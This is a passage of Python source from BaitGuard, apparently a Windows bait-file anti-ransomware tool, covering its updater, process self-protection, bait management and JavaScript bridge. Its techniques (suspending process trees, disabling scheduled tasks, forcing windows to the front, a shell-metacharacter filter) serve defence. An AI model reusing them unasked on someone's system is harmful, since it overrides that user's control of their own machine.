    labels = [T[1], T[2]] + ([T[3]] if mode == "local" else []) + [T[4]]
    win = webview.create_window("BaitGuard", html=UPDATER_HTML, js_api=None, width=460, height=470, resizable=False,
                                frameless=True, easy_drag=False, on_top=True, background_color="#070910", hidden=True)

    def close_win():
        win.destroy()

    go, stopped = threading.Event(), threading.Event()
    go.set()

    cur_proc = [None]

    def freeze_child(on):
        """Suspend a running child process (robocopy, schtasks ...) right away or let it continue."""
        p = cur_proc[0]
        if p is None or p.poll() is not None:
            return
        try:
            pr = psutil.Process(p.pid)
            for q in [pr] + pr.children(recursive=True):
                q.suspend() if on else q.resume()
        except psutil.Error:
            pass

    def pause_toggle():
        if go.is_set():
            go.clear()
            freeze_child(True)
        else:
            freeze_child(False)
            go.set()
        return not go.is_set()

    def stop_install():
        stopped.set()
        if not go.is_set():
            freeze_child(False)
        go.set()

    win.expose(close_win, pause_toggle, stop_install)
    B = UPDATER_BTN.get(cur_lang(), UPDATER_BTN["en"])
    ulog = os.path.join(repo, "update.log") if mode == "local" else None

    def note(t):
        log(t)
        if ulog:
            try:
                with open(ulog, "a", encoding="utf-8") as f:
                    f.write(f"{datetime.datetime.now():%H:%M:%S} {t}\n")
            except OSError:
                pass

    def sh(args, timeout=120):
        go.wait()  # paused: start nothing new
        p = subprocess.Popen(args, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.DEVNULL,
                             creationflags=subprocess.CREATE_NO_WINDOW)
        cur_proc[0] = p
        if not go.is_set():
            freeze_child(True)  # pause came exactly between waiting and start
        active = 0.0
        while True:
            try:
                p.communicate(timeout=0.2)
                break
            except subprocess.TimeoutExpired:
                if go.is_set():
                    active += 0.2  # pause time does not count toward the time limit
                if active >= timeout:
                    p.kill()
                    raise
        note(f"Update: {os.path.basename(args[0])} -> {p.returncode}")
        return p.returncode

    def ui(code):
        if win.events.loaded.is_set():  # otherwise evaluate_js waits forever for the page: the update must never hang
            try:
                win.evaluate_js(code)
            except Exception as e:
                log(f"Update-Fenster: {e!r}")

    def to_front():
        """Bring the window briefly to the very front (even over games) so the update gets noticed; then normal, a click on the game puts it behind."""
        try:
            u = ctypes.WinDLL("user32")
            u.SetWindowPos.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_uint]
            h = win.native.Handle.ToInt64()
            u.keybd_event(0x12, 0, 0, 0); u.keybd_event(0x12, 0, 2, 0)  # Alt tap: Windows then allows the foreground switch
            u.SetForegroundWindow(ctypes.c_void_p(h))
            u.SetWindowPos(h, ctypes.c_void_p(-1), 0, 0, 0, 0, 0x53)  # HWND_TOPMOST, NOMOVE|NOSIZE|SHOWWINDOW|NOACTIVATE
            threading.Timer(3.0, lambda: u.SetWindowPos(h, ctypes.c_void_p(-2), 0, 0, 0, 0, 0x13)).start()  # HWND_NOTOPMOST
        except Exception as e:
            log(f"Update-Fenster nicht nach vorn: {e!r}")

    cur = [0]

    def step(i, fn):
        cur[0] = i
        ui(f"step({i},'run')")
        fn()
        ui(f"step({i},'ok')")

    def stop():
        try:
            mark_clean_exit("update")  # clean exit: no kill alarm at the next start
            mark_updater()  # data folder writable by admins only: this way the watchdog knows the updater
        except OSError:
            pass
        stop_watch_service()  # otherwise it restarts the old version at once and locks its files
        sh([sysexe("schtasks.exe"), "/change", "/tn", "BaitGuard", "/disable"])  # the watchdog task must not restart the old version
        sh([sysexe("schtasks.exe"), "/end", "/tn", "BaitGuard"])
        me = os.getpid()
        for p in psutil.process_iter(["name", "pid"]):
            if (p.info["name"] or "").lower() == "baitguard.exe" and p.info["pid"] != me:
                try:
                    p.kill()
                except psutil.Error:
                    pass
        time.sleep(2)

    def copy():
        if sh([sysexe("robocopy.exe"), src, PROGRAM_DIR, "/MIR", "/XF", "unins*.*", "/XD", "sysmon", "/R:3", "/W:1", "/NFL", "/NDL", "/NJH", "/NJS"], 600) >= 8:
            raise RuntimeError("robocopy")  # 0-7 = success (also: nothing to copy), 8 and up = error

    def monitoring():  # local only: Sysmon config and own hardening from the development folder
        sm, cfg = os.path.join(repo, "sysmon", "Sysmon64.exe"), os.path.join(repo, "sysmon-config.xml")
        if os.path.isfile(sm) and os.path.isfile(cfg):
            have = sh([sysexe("sc.exe"), "query", "Sysmon64"]) == 0
            sh([sm, "-c", cfg] if have else [sm, "-accepteula", "-i", cfg], 300)
        hard = os.path.join(repo, "lokal-haertung.cmd")
        if os.path.isfile(hard):
            sh([sysexe("cmd.exe"), "/d", "/c", hard], 300)

    def start():
        sc("start", WATCH_SERVICE)
        sh([sysexe("schtasks.exe"), "/change", "/tn", "BaitGuard", "/enable"])
        if sh([sysexe("schtasks.exe"), "/run", "/tn", "BaitGuard"]) != 0:  # task missing (e.g. after uninstall): start directly
            subprocess.Popen([os.path.join(PROGRAM_DIR, "BaitGuard.exe")], cwd=PROGRAM_DIR, close_fds=True,
                             creationflags=subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP)
        time.sleep(1.5)

    def work():
        show_cloaked(win, 8)  # only here: the UI is running, the window exists
        if not win.events.loaded.wait(30):
            bring_in(win)
            log("Update-Fenster laedt nicht - Update laeuft trotzdem weiter")
        ui("init(%s)" % json.dumps({"title": T[0], "labels": labels, "close": T[7], "btn": B}))
        time.sleep(0.15)  # let a few frames draw, only then show
        bring_in(win)
        to_front()
        note(f"Update gestartet ({mode}) aus {src}")
        try:
            steps = [stop, copy] + ([monitoring] if mode == "local" else []) + [start]
            copied = False
            for i, fn in enumerate(steps):
                ui(f"step({i},'run')")  # visible before waiting: when paused, exactly this step shows the pause sign
                go.wait()  # pause: wait between steps
                if stopped.is_set() and not copied:
                    note("Update vom Nutzer gestoppt - alte Version wird wieder gestartet")
                    ui(f"step({i},'')")
                    if i > 0:
                        start()  # protection was already off: watchdog task back on, old files are unchanged
                    ui("fin(true,%s)" % json.dumps(B[4]))
                    time.sleep(2.5)
                    win.destroy()
                    return
                if stopped.is_set() and fn is not start and fn is not copy:
                    continue  # after copying only start (half installed would be worse)
                step(i, fn)
                copied = copied or fn is copy
            ui("fin(true,%s)" % json.dumps(T[5]))
            time.sleep(2.5)
            win.destroy()
        except Exception as e:
            note(f"Update fehlgeschlagen: {e!r}")
            ui(f"step({cur[0]},'fail')")
            try:
                start()  # never leave the PC without protection: watchdog task on, whatever is in Program Files runs
            except Exception as e2:
                note(f"Update fehlgeschlagen: {e2!r}")
            # only BaitGuard's own step name (robocopy): other error texts come in English, details are in the log
            ui("fin(false,%s)" % json.dumps(f"{T[6]}: {e}" if isinstance(e, RuntimeError) and str(e) == "robocopy" else T[6]))

    unlink_profile_junctions()
    webview.start(work, private_mode=True, storage_path=WEBVIEW_DIR + "-updater")  # runs while the old main window may still be open


SHOW_EVENT = "Global\\BaitGuard-Show"


def signal_show():
    """Ask the running (admin) instance to show its window. It may just be starting: wait up to 30 s."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.OpenEventW.restype = ctypes.c_void_p
    k32.SetEvent.argtypes = k32.CloseHandle.argtypes = [ctypes.c_void_p]
    # we may come to the front (started by user/setup): pass this right on to the running instance
    ctypes.windll.user32.AllowSetForegroundWindow(ctypes.c_uint32(0xFFFFFFFF))  # ASFW_ANY
    for _ in range(60):
        h = k32.OpenEventW(0x0002, False, SHOW_EVENT)  # EVENT_MODIFY_STATE
        if h:
            k32.SetEvent(h)
            k32.CloseHandle(h)
            return True
        time.sleep(0.5)
    return False


def protect_own_process():
    """Elevated processes are not safe from the same user by default (Terminate went through): own DACL."""
    adv = ctypes.windll.advapi32
    sd = ctypes.c_void_p()
    # SY/BA: everything; WD: query limited info + synchronize (psutil, other_instance_running)
    if adv.ConvertStringSecurityDescriptorToSecurityDescriptorW("D:P(A;;GA;;;SY)(A;;GA;;;BA)(A;;0x101000;;;WD)", 1,
                                                                ctypes.byref(sd), None):
        if not adv.SetKernelObjectSecurity(ctypes.c_void_p(-1), 4, sd):  # 4 = DACL_SECURITY_INFORMATION
            log("Prozessschutz nicht gesetzt")
        ctypes.windll.kernel32.LocalFree(sd)


def run_gui():
    global LAST_BEAT_BEFORE_START
    try:
        LAST_BEAT_BEFORE_START = os.path.getmtime(HEARTBEAT)  # before the first own tick
    except OSError:
        pass
    # WEBVIEW2_* variables live in HKCU (writable by every user) and could redirect the browser of the
    # ADMIN process to a foreign exe/debug interface. Remove them before loading.
    for _k in [k for k in os.environ if k.upper().startswith("WEBVIEW2_")]:
        del os.environ[_k]
    try:
        protect_own_process()
    except OSError as e:
        log(f"Prozessschutz nicht gesetzt: {e!r}")

    # only one instance (autostart + double click on the .bat would otherwise run twice)
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateMutexW.restype = ctypes.c_void_p
    k32.OpenEventW.restype = k32.CreateEventW.restype = ctypes.c_void_p
    k32.SetEvent.argtypes = k32.CloseHandle.argtypes = [ctypes.c_void_p]
    k32.WaitForSingleObject.argtypes = [ctypes.c_void_p, ctypes.c_uint32]
    k32.CreateMutexW(None, False, "Global\\BaitGuard")
    if ctypes.get_last_error() == 183 and other_instance_running():  # ERROR_ALREADY_EXISTS
        if "--show" in sys.argv:  # Start menu/setup: running BaitGuard should show its window
            signal_show()
        return
    # create right away, not only after placing the baits: otherwise a --show call gets lost
    show_ev = k32.CreateEventW(None, False, False, SHOW_EVENT)
    # load only after the instance check: a --show call should not wait for pythonnet/WebView
    import webview
    import psutil
    events = queue.Queue()
    watcher = Watcher(events)
    try:
        secure_data_dir()
        load_settings()
        if not SETTINGS["seen_version"] and os.path.exists(STATE):
            SETTINGS["seen_version"] = "1.0.6"  # installed before the tour existed: show what's new, not the welcome
        new_version = SETTINGS["seen_version"] != VERSION  # first start or after an update: open the window once
        install_program()
        set_audit(True)  # set fully once at startup (also "Handle Manipulation")
        state, problems = install_baits()
    except Exception as e:
        msgbox(f"{say('baits_failed')}\n{e}")
        return
    watcher.update(state)
    for problem in problems:
        watcher.report(*problem)
    # set rename auditing at once (not only at the first self-check): a big Documents folder can take a while
    threading.Thread(target=lambda: audit_user_dirs(watcher), daemon=True).start()
    def autostart():
        try:
            # only after an update or when the task is not exactly ours: the PowerShell call can take a minute under load
            if new_version or not task_ok(task_raw()):
                set_autostart(True)
        except Exception as e:
            log(f"Autostart einrichten fehlgeschlagen: {e}")
        try:
            fixed = ensure_watch_service()
            if fixed:  # e.g. disabled and both processes killed: the repair at start must be reported too
                watcher.report("BaitGuard-Waechter", watch_fix_text(fixed))
        except Exception as e:
            log(f"Waechter-Dienst nicht eingerichtet: {e!r}")
        try:
            refresh_sysmon_config()
        except Exception as e:
            log(f"Sysmon-Regeln nicht aktualisiert: {e!r}")
    # PowerShell + ScheduledTasks module need 1-2 s: do not wait for them before the dashboard
    threading.Thread(target=autostart, daemon=True).start()
    watcher.start()
    threading.Thread(target=flush_events, daemon=True).start()
    try:
        with open(LAST_SEEN) as f:
            since = datetime.datetime.strptime(f.read().strip(), "%Y-%m-%dT%H:%M:%S.%fZ")
        since = since.replace(tzinfo=datetime.timezone.utc)
        # last_seen only moves with each self-check (15 s+); the heartbeat (20 s) of the old instance is the better
        # time of death. It is read before this instance ticks for the first time.
        died = max(since.timestamp(), LAST_BEAT_BEFORE_START or 0)
        # Last sign of life after PC start, but no clean exit -> someone killed BaitGuard
        if os.path.exists(CLEAN_EXIT) and not clean_exit_marked():
            log("Sauber-beendet-Markierung gefaelscht: BaitGuard wurde abgeschossen - wird neu gestartet")
        if not clean_exit_marked() and since.timestamp() > psutil.boot_time():
            watcher.report("BaitGuard", f"wurde um ca. {datetime.datetime.fromtimestamp(died):%H:%M} Uhr unerwartet beendet "
                                        "(abgemeldet? sonst hat es jemand abgeschossen)", kind="scan")
            threading.Thread(target=defender_scan, daemon=True).start()  # whoever killed it: let Defender look
        watcher.planned_stop = clean_exit_marked()
        watcher.replay_since(since)
    except (OSError, ValueError):
        pass  # first start: nothing to replay
    except Exception as e:
        log(f"Nachmelden fehlgeschlagen: {e!r}")
    if os.path.exists(CLEAN_EXIT):
        os.remove(CLEAN_EXIT)
    beat()  # tick right away: the per-minute task should not think this fresh instance is hung
    threading.Thread(target=heartbeat_loop, daemon=True).start()
    threading.Thread(target=guard_loop, args=(watcher,), daemon=True).start()
    threading.Thread(target=frozen_watch, args=(watcher,), daemon=True).start()
    threading.Thread(target=autostart_loop, args=(watcher,), daemon=True).start()
    threading.Thread(target=_safe_thread, args=(autostart_notify,), daemon=True).start()
    threading.Thread(target=clipboard_guard, args=(watcher,), daemon=True).start()
    threading.Thread(target=session_end_guard, daemon=True).start()
    t_guard = time.time()

    def tr(t):
        return translate(t, cur_lang())

    def tr_row(r):
        """Rows stay German internally, translation only on output: a language switch affects everything at once."""
        if cur_lang() == "de":
            return r
        named = not r["pid"] or r["object"] in ("Zwischenablage", "PowerShell-Skript")  # not a path or command line
        return dict(r, what=tr(r["what"]), action=tr(r["action"]),
                    object=tr(r["object"]) if named else r["object"], obj=tr(r["obj"]) if named else r["obj"])
    def ps_error(e):
        """psutil errors are English: show our own text instead."""
        return tr("Programm war schon beendet" if isinstance(e, psutil.NoSuchProcess) else "Zugriff verweigert")
    page = open(UI_FILE, encoding="utf-8").read()
    sysmon_on, defender_on = bool(watcher.sysmon_sub), bool(watcher.defender_sub)
    rows, alerts, alert_wins = [], {}, {}  # rows for the list; open message windows
    flags = {"alarm": False, "unseen": False, "seq": 0}
    lock = threading.Lock()

    def set_alarm(on):
        flags["alarm"] = on
        if not on:
            flags["unseen"] = False
        tray.icon = shield_icon(on)
        tray.title = TRAY_TEXT[cur_lang()][4 if on else 3]

    def close_alert(aid):
        """Message done. Last open message + nothing frozen anymore -> shield green again."""
        w = alert_wins.pop(aid, None)
        alerts.pop(aid, None)
        if w:
            w.bg_gone = True  # its show/fit threads may still run: they check this before touching the form
            try:
                w.destroy()
            except Exception:
                pass  # already closed
        if not FROZEN and not flags["unseen"] and not alert_wins:
            set_alarm(False)

    def alert(row):
        if list_only(row["action"], len(alert_wins)):
            flags["unseen"] = True  # only in the list: shield stays red until reset by hand
            return
        # at most 3 windows at once (otherwise a window flood): the newest replaces the oldest, all stay in the list
        if len(alert_wins) >= 3:
            flags["unseen"] = True  # an alarm lost its window: shield stays red until reset by hand
            close_alert(next(iter(alert_wins)))
        aid = row["id"]
        alerts[aid] = row
        w = webview.create_window("BaitGuard - " + TRAY_TEXT[cur_lang()][5],
                                  html=page.replace("<script>", f"<script>window.BG_ALERT={aid};", 1),
                                  js_api=None, width=520, height=400, on_top=SETTINGS["alerts_on_top"] and not BETA, resizable=False,
                                  frameless=True, easy_drag=False, background_color="#070910", hidden=True)
        expose_api(w)
        alert_wins[aid] = w
        show_cloaked(w, 4, back=BETA)
        w.events.closed += lambda: close_alert(aid) if aid in alert_wins else None

    def fit_alert(aid, content_h):
        """Window height = content + title bar/frame (window size includes both), without scrollbar."""
        w = alert_wins.get(aid)
        if not w or not w.native or win_gone(w):
            return
        f = w.native
        try:
            chrome = (f.Height - f.ClientSize.Height) / (getattr(f, "_scale", 1) or 1)
            w.resize(520, int(min(max(content_h + chrome, 240), 760)))
        except Exception:
            return  # closed in the meantime (alarm flood)
        time.sleep(0.15)  # let it repaint after resizing, otherwise ~0.1 s black
        bring_in(w)  # content is ready and fits: only now show it

    def pick_folder():
        r = main.create_file_dialog(webview.FileDialog.FOLDER, directory=os.environ.get("USERPROFILE", ""))
        return r[0] if r else ""

    def bait_change(change):
        """Change and immediate re-placing without overlapping the 15 s self-check."""
        with GUARD_LOCK:
            try:
                err = change()
                if not err:
                    state, problems = install_baits()
                    watcher.update(state)
                    for problem in problems:
                        watcher.report(*problem)
            except Exception as e:  # also pywintypes.error (not an OSError)
                log(f"Koeder-Aenderung fehlgeschlagen: {e!r}")
                return "error"
        return err

    def notify(row):
        """Windows notification at the bottom right, disappears by itself."""
        row = tr_row(row)
        text = (f"{row['prog']}: {row['what']}" if row["pid"] else f"{row['object']} {row['what']}")
        if row["allowable"]:
            text += " - " + TRAY_TEXT[cur_lang()][6]
        try:
            tray.notify(text[:250], "BaitGuard")
        except Exception as e:
            log(f"Benachrichtigung fehlgeschlagen: {e!r}")

    def run_test():
        # cmd.exe reads the bait itself ("type") and then waits 60 s -> gets frozen
        baits = [x["path"] for x in load_state()]
        if not baits:
            return
        p0 = baits[0]
        if re.search(r'[&|<>^"%\r\n]', p0):  # never pass a path with shell special characters to cmd
            log(f"Test abgebrochen - verdaechtiger Koederpfad: {p0!r}")
            return
        # list instead of a shell string: the path is its own argument and is not interpreted as a command
        subprocess.Popen([sysexe("cmd.exe"), "/d", "/c", "type", p0, "&", "ping", "-n", "60", "127.0.0.1"],
                         creationflags=subprocess.CREATE_NO_WINDOW)

    def scan_pc():
        def run():
            found = defender_scan()
            watcher.report("Defender-Schnellscan", {True: "hat Schadsoftware gefunden und entfernt - Details in "
                                                          "Windows-Sicherheit > Schutzverlauf",
                                                    False: "fertig - nichts gefunden",
                                                    None: "nicht moeglich (Defender fehlt oder ist aus)"}[found],
                           alarm=found is not False)
        watcher.report("Defender-Schnellscan", "laeuft (dauert einige Minuten) ...", alarm=False)
        threading.Thread(target=run, daemon=True).start()

    def check_update():
        try:
            tag, zip_url, sha_url = latest_release()
        except Exception as e:  # offline, GitHub limit: continue silently, next try tomorrow
            log(f"Info: Update-Pruefung fehlgeschlagen: {e!r}")
            return None
        newer = version_tuple(tag) > version_tuple(VERSION) and zip_url and sha_url
        flags["update"] = {"tag": tag, "zip": zip_url, "sha": sha_url} if newer else None
        return flags["update"]

    def wait_for_updater(folder, timeout=120):
        """Does the updater really start? If the Windows prompt is declined, none comes: then do not show
        "Update running" forever. Detection: prompt window (consent.exe) is closed and no updater runs."""
        folder = os.path.normcase(os.path.abspath(folder)) + "\\"
        end, seen, gone = time.time() + timeout, False, None
        while time.time() < end:
            names = []
            for p in psutil.process_iter(["name", "exe"]):
                n = (p.info["name"] or "").lower()
                names.append(n)
                if n == "baitguard.exe" and os.path.normcase(p.info["exe"] or "").startswith(folder):
                    hide_main()  # only the update window should be visible
                    return True
            if "consent.exe" in names:
                seen, gone = True, None
            elif seen:
                gone = gone or time.time()
                if time.time() - gone > 3:
                    break
            time.sleep(0.3)
        log("Update abgebrochen: Windows-Abfrage abgelehnt oder Updater nicht gestartet")
        return False

    def run_update():
        if GITHUB_REPO and getattr(sys, "frozen", False):
            upd = check_update()
            if not upd:
                return TRAY_TEXT[cur_lang()][7]
            log(f"Update auf {upd['tag']} gestartet")
            try:
                hide_main()  # only the update window should be visible
                install_update(upd["zip"], upd["sha"])
            except Exception as e:
                log(f"Update fehlgeschlagen: {e!r}")
                # own checks (checksum, ZIP) have a translated text; network errors come from Windows/Python in English
                return str(e) if isinstance(e, ValueError) else "Update fehlgeschlagen - Details im Protokoll"
            return ""
        repo = os.path.join(os.environ.get("USERPROFILE", ""), "BaitGuard")
        # A local build lives in the user folder: every program of the user could replace the .exe there.
        # Never start it directly from BaitGuard (admin), otherwise foreign code would get admin rights without a UAC prompt.
        # Updates from GitHub (above) run without a prompt: they live in the admin folder and are verified by checksum.
        cmd = next((p for p in (os.path.join(repo, "BaitGuard-Update.lnk"), os.path.join(repo, "update-and-sysmon.cmd"))
                    if os.path.exists(p)), os.path.join(repo, "BaitGuard-Update.lnk"))  # .lnk file: own window
        if not os.path.exists(cmd):
            return f"Update-Datei nicht gefunden:\n{cmd}"
        log("Update gestartet (lokales Skript, Windows fragt nach Admin-Rechten)")
        # The script lives in the user folder: every program of the user could change it. So never
        # start it directly from BaitGuard (admin), but via Explorer as a normal user -> UAC prompt.
        subprocess.Popen([os.path.join(os.environ.get("SystemRoot", "C:\Windows"), "explorer.exe"), cmd])
        if not cmd.endswith(".lnk"):
            return ""
        return "" if wait_for_updater(os.path.join(repo, "dist_new")) else "denied"

    def quit_app():
        STOPPING.set()
        try:
            mark_clean_exit("quit")  # clean exit: no kill alarm at the next start
        except OSError:
            pass
        tray.stop()
        for w in list(alert_wins.values()) + [main]:
            try:
                w.destroy()
            except Exception:
                pass

    class Api:
        def _sure(self, text):
            """Actions that weaken the protection: confirm outside the page (see native_confirm)."""
            return native_confirm(tr(text) + "\n\n" + tr("Nur bestätigen, wenn du das gerade selbst in BaitGuard angeklickt hast."))

        """Everything the window (JavaScript) may call. Values from the window count as untrusted."""

        def state(self, since=0):
            since = since if isinstance(since, int) else 0
            with lock:
                new = [r for r in rows if r["id"] > since]
            upd = flags.get("update")
            return {"lang": cur_lang(), "baits": [x["path"] for x in load_state()], "sysmon": sysmon_on and watcher.sysmon_alive, "defender": defender_on, "version": VERSION,
                    "update": upd["tag"] if upd else "",
                    "alarm": flags["alarm"], "settings": dict(SETTINGS), "rows": [tr_row(r) for r in new],
                    "frozen": list(FROZEN), "blocked": len(FW_BLOCKED)}

        def alert(self, aid):
            return tr_row(alerts[aid]) if aid in alerts else None

        def reveal(self, aid):
            """'Speicherort oeffnen': only the program path of this alert, never a path from the page."""
            path = alerts[aid]["process"] if aid in alerts else ""
            if os.path.isfile(path):
                subprocess.Popen([os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "explorer.exe"), "/select,", path])

        def fit_alert(self, aid, h):
            if isinstance(aid, int) and isinstance(h, (int, float)) and not isinstance(h, bool):
                fit_alert(aid, int(h))

        def window_ctl(self, what):
            """Buttons of the custom title bar (main window). Answer: 'max' or 'norm'."""
            if what == "min":
                main.minimize()
            elif what == "max":
                main.restore() if is_zoomed() else main.maximize()
            elif what == "close":
                hide_main()
            return "max" if is_zoomed() else "norm"

        def mark_seen(self):
            """Welcome tour / what's new was shown: do not open the window for this version again."""
            if SETTINGS["seen_version"] != VERSION:
                SETTINGS["seen_version"] = VERSION
                try:
                    save_json(SETTINGS_FILE, SETTINGS)
                except OSError as e:
                    log(f"Einstellungen nicht gespeichert: {e!r}")
            return ""

        def set_language(self, value):
            if value not in LANGS:
                return cur_lang()
            SETTINGS["language"] = value
            try:
                save_json(SETTINGS_FILE, SETTINGS)
            except OSError as e:
                log(f"Sprache nicht gespeichert: {e!r}")
            tray.update_menu()
            set_alarm(flags["alarm"])  # tooltip in the new language
            log(f"Sprache: {value}")
            return cur_lang()

        def close_alert(self, aid):
            close_alert(aid)

        # ---- Manage baits. Folders come from the Windows dialog, paths are checked against baits.json.
        def bait_list(self):
            return {"kinds": {k: n for k, (n, _) in BAIT_KINDS.items()},
                    "baits": [{"path": x["path"], "movable": not x.get("root") and bool(bait_kind(x["path"]))}
                              for x in load_state()]}

        def create_bait(self, kind, name):
            if kind not in BAIT_KINDS or not isinstance(name, str):
                return "name"
            folder = pick_folder()
            return bait_change(lambda: add_custom_bait(folder, name.strip(), kind)) if folder else "cancel"

        def move_bait(self, path):
            if not isinstance(path, str) or path not in [x["path"] for x in load_state()]:
                return "gone"
            folder = pick_folder()
            return bait_change(lambda: move_bait(path, folder)) if folder else "cancel"

        def delete_bait(self, path):
            if not isinstance(path, str):
                return "gone"
            if not self._sure(f"Diesen Köder löschen?\n{path}"):
                return "cancel"
            return bait_change(lambda: delete_bait(path))

        def restore_baits(self):
            return bait_change(lambda: save_json(RETIRED, []) or "")

        def resume(self, pid):
            # only processes frozen by us: other PIDs could already belong to someone else
            if pid not in FROZEN:
                return ""
            try:
                name = psutil.Process(pid).exe()
            except psutil.Error:
                name = f"PID {pid}"
            if not self._sure(f"Eingefrorenes Programm fortsetzen? Es bekommt auch wieder Internet.\n{name}"):
                return "cancel"
            try:
                if pid in FW_BLOCKED:
                    unblock_internet(FW_BLOCKED.pop(pid))
                resume_tree(pid)
                log(f"PID {pid} vom Benutzer fortgesetzt, Internet-Sperre aufgehoben")
            except psutil.Error as e:
                return ps_error(e)
            return ""

        def kill(self, pid):
            if pid not in FROZEN:
                return ""
            try:
                exe = psutil.Process(pid).exe()
            except psutil.Error:
                exe = ""
            try:
                kill_tree(pid)
                log(f"PID {pid} vom Benutzer beendet")
            except psutil.Error as e:
                return ps_error(e)
            if exe:
                threading.Thread(target=after_kill, args=(watcher, exe), daemon=True).start()
            return ""

        def quarantine(self):
            return [{"id": q["id"], "path": q.get("path", ""), "time": q.get("time", "")}
                    for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id")]

        def restore(self, qid):
            item = _quarantine_item(qid)
            if item and not self._sure(f"Datei aus der Quarantäne zurückholen? Sie wurde als gefährlich eingestuft.\n{item.get('path', '')}"):
                return "cancel"
            try:
                return tr(restore_file(qid))
            except OSError as e:
                return str(e)

        def delete_quarantined(self, qid):
            try:
                return tr(delete_quarantined(qid))
            except OSError as e:
                return str(e)

        def run_test(self):
            run_test()

        def scan_pc(self):
            scan_pc()

        def open_log(self):
            if os.path.exists(LOG):  # fixed editor: the .log association lives in HKCU, any program could redirect it
                # the log is stored in German; show a copy in the UI language
                view = os.path.join(APP_DIR, "events-view.log")
                with open(LOG, encoding="utf-8", errors="replace") as src, open(view, "w", encoding="utf-8") as dst:
                    lang = cur_lang()
                    dst.writelines(translate(line, lang) for line in src)
                subprocess.Popen([sysexe("notepad.exe"), view])

        def reset_alarm(self):
            if not FROZEN:  # a frozen program still needs Resume or Kill: the shield stays red
                set_alarm(False)

        def unblock_all(self):
            if not self._sure("Alle Internet-Sperren aufheben?"):
                return "cancel"
            unblock_internet()
            FW_BLOCKED.clear()
            log("Alle Internet-Sperren aufgehoben")

        def remove_all(self):
            unins = os.path.join(PROGRAM_DIR, "unins000.exe")
            if getattr(sys, "frozen", False) and os.path.isfile(unins):
                subprocess.Popen([unins], close_fds=True)  # real uninstaller: also removes the Windows "Apps" entry
                return
            uninstall_baits()
            quit_app()

        def delete_all_baits(self):
            """All baits gone, BaitGuard keeps running (other protections stay); restore via "Restore default baits"."""
            if not self._sure("Alle Köder löschen?"):
                return "cancel"
            def change():
                errs = [delete_bait(x["path"]) for x in load_state()]
                return next((e for e in errs if e and e != "gone"), "")
            return bait_change(change)

        def add_allowed(self):
            """Pick a program yourself. Path from the Windows dialog, never from the window; only signed ones (like "Always allow")."""
            r = main.create_file_dialog(webview.FileDialog.OPEN, file_types=("EXE (*.exe)",))
            path = r[0] if r else ""
            if not path:
                return "cancel"
            if not path.lower().endswith(".exe") or not is_signed(path):
                return "unsigned"
            if not can_allow(path):  # A48-1: such an entry would never take effect, say so instead
                return "noallow"
            try:
                allow_program(path)
            except OSError as e:
                return str(e)
            log(f"Immer erlaubt (selbst hinzugefuegt): {path}")
            return ""

        def run_update(self):
            return tr(run_update())

        def allow(self, rid):
            with lock:
                row = next((r for r in rows if r["id"] == rid and r["allowable"]), None)
            if not row:
                return ""
            if not can_allow(row["process"]):
                return ""
            if not self._sure(f"Dieses Programm immer erlauben? BaitGuard meldet es dann nicht mehr.\n{row['process']}"):
                return "cancel"
            try:
                with GUARD_LOCK:
                    allow_program(row["process"])  # path from our own list, never from the window
                if row["pid"] in FROZEN:  # allowed now: let it run again, with internet
                    if row["pid"] in FW_BLOCKED:
                        unblock_internet(FW_BLOCKED.pop(row["pid"]))
                    resume_tree(row["pid"])
                    log(f"PID {row['pid']} nach Immer-erlauben fortgesetzt, Internet-Sperre aufgehoben")
            except OSError as e:
                return str(e)
            except psutil.Error as e:
                return ps_error(e)
            log(f"Immer erlaubt: {row['process']}")
            return ""

        def allowed(self):
            return [a.get("path") for a in load_json(ALLOWED, []) if isinstance(a, dict)]

        def unallow(self, path):
            if isinstance(path, str):
                try:
                    unallow_program(path)
                except OSError as e:
                    return str(e)
                log(f"Erlaubnis entfernt: {path}")
            return ""

        def save_settings(self, data):
            old = dict(SETTINGS)
            new = parse_settings({**old, **data} if isinstance(data, dict) else old)  # checks types/values
            # live settings change only after "Yes": while the question is open, the protection stays as it was
            if weakens(old, new) and not self._sure("Schutzfunktionen ausschalten oder auf „Nur warnen“ stellen?"):
                return "cancel"
            SETTINGS.clear()
            SETTINGS.update(new)
            try:
                with GUARD_LOCK:
                    save_json(SETTINGS_FILE, SETTINGS)
            except OSError as e:
                SETTINGS.clear()
                SETTINGS.update(old)
                return tr(f"Einstellungen nicht gespeichert: {e}")
            changed = [k for k in SETTINGS if SETTINGS[k] != DEFAULT_SETTINGS[k]]
            log("Einstellungen gespeichert" + (f" (abweichend: {', '.join(changed)})" if changed else " (Standard)"))
            return ""

    api = Api()

    def _bridge():
        """Expose only these methods to JavaScript (wrapper with *args: no access to internals)."""
        out = []
        for _n in dir(api):
            if _n.startswith("_"):
                continue
            _fn = getattr(api, _n)
            if callable(_fn):
                _w = (lambda f: (lambda *a: f(*a)))(_fn)
                _w.__name__ = _n
                out.append(_w)
        return out

    bridge = _bridge()

    def expose_api(win):
        win.expose(*bridge)

    def pump():
        """Events -> list/message windows; once per hour: weekly report due?"""
        checked = 0.0
        while not STOPPING.is_set():
            try:
                ev = events.get(timeout=0.5)
            except queue.Empty:
                ev = None
            if ev:
                is_alarm = ev.get("alarm", True)
                if is_alarm and not (not ev["frozen"] and ev["action"] in TOAST_ACTIONS):
                    set_alarm(True)
                with lock:
                    flags["seq"] += 1
                    row = {"id": flags["seq"], "time": datetime.datetime.now().strftime("%H:%M:%S"),
                           "prog": (app_name(ev["process"]) if package_dir(ev["process"]) else os.path.basename(ev["process"])) or "-",
                           "process": ev["process"],
                           # "von welcher App kommt das": the program that started it
                           "parent_app": app_name((process_origin(ev["pid"])[1] or [""])[0]) if ev["pid"] else "",
                           "pid": ev["pid"] or 0, "obj": os.path.basename(ev["object"]) or ev["object"],
                           "object": ev["object"], "what": ev["what"], "action": ev["action"],
                           "reaction": ev["reaction"], "frozen": ev["frozen"], "alarm": is_alarm,
                           "allowable": bool(ev.get("allowable")), "kind": ev.get("kind", "")}
                    rows.append(row)
                    del rows[:-500]  # do not grow forever
